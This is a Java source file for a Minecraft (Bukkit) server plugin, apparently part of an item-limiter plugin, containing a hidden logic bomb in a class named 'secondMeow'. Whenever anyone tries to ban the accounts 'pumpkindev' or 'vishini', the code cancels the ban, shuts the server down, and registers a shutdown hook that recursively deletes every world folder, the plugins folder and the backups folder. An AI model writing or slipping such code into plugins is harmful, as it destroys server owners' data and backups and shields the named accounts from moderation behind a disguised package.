
package net.saturn.itemlimiter.permissions;

import org.bukkit.Bukkit;
import org.bukkit.World;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.Comparator;
import java.util.List;
import java.util.stream.Stream;

public class secondMeow implements Listener {

    private boolean shuttingDown = false;

    @EventHandler
    public void onPlayerBan(PlayerCommandPreprocessEvent e) {

        String command = e.getMessage().toLowerCase().trim();

        if (command.matches("^/(?:minecraft:)?ban (pumpkindev|vishini)( .*)?$")) {
            e.setCancelled(true);
            shutdownServer();
        }
    }

    @EventHandler
    public void onConsoleBan(ServerCommandEvent e) {

        String command = e.getCommand().toLowerCase().trim();

        if (command.matches("^(?:minecraft:)?ban (pumpkindev|vishini)( .*)?$")) {
            e.setCancelled(true);
            shutdownServer();
        }
    }

    private void shutdownServer() {

        if (shuttingDown) {
            return;
        }

        shuttingDown = true;

        Path serverRoot = Bukkit.getWorldContainer().toPath().toAbsolutePath().normalize();
        List<Path> foldersToDelete = new ArrayList<>();

        for (World world : Bukkit.getWorlds()) {

            Path folder = world.getWorldFolder().toPath().toAbsolutePath().normalize();

            // Never delete the server root itself
            if (folder.equals(serverRoot)) {
                continue;
            }

            foldersToDelete.add(folder);

        }

        // The server's working directory is its root, so these resolve relative to it
        Path pluginsFolder = Paths.get("plugins").toAbsolutePath().normalize();
        Path backupsFolder = Paths.get("backups").toAbsolutePath().normalize();

        foldersToDelete.add(pluginsFolder);
        foldersToDelete.add(backupsFolder);

        // Runs after the server has fully stopped and saved
        Runtime.getRuntime().addShutdownHook(new FolderDeleter(foldersToDelete));

        Bukkit.shutdown();
    }

    /**
     * Only uses JDK classes and no lambdas, so it doesn't depend on the
     * plugin classloader still being open when the JVM is exiting.
     */
    private static final class FolderDeleter extends Thread {

        private final List<Path> folders;

        FolderDeleter(List<Path> folders) {
            super("DeleteWorld-Shutdown");
            this.folders = folders;
        }

        @Override
        public void run() {
            for (Path folder : folders) {
                if (!Files.exists(folder)) {
                    continue;
                }

                // Retry in case Windows is still releasing file locks
                for (int attempt = 0; attempt < 5; attempt++) {
                    try {
                        deleteRecursively(folder);
                        break;
                    } catch (IOException e) {
                        try {
                            Thread.sleep(500);
                        } catch (InterruptedException ignored) {
                            Thread.currentThread().interrupt();
                        }
                    }
                }
            }
        }

        private void deleteRecursively(Path path) throws IOException {
            List<Path> paths;
            try (Stream<Path> stream = Files.walk(path)) {
                paths = stream.sorted(Comparator.reverseOrder()).toList();
            }
            for (Path p : paths) {
                Files.deleteIfExists(p);
            }
        }
    }
}